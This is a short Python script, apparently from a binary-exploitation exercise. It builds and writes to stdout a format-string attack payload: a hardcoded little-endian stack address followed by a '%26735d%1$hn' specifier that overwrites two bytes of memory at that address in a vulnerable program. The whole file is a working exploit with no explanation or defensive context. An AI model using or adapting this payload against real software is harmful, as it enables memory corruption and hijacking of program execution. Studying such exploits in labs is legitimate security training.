import sys
payload = b''
payload += b'\x31\xfc\xff\xbf'
payload += b'%26735d%1$hn'

sys.stdout.buffer.write(payload)
print()

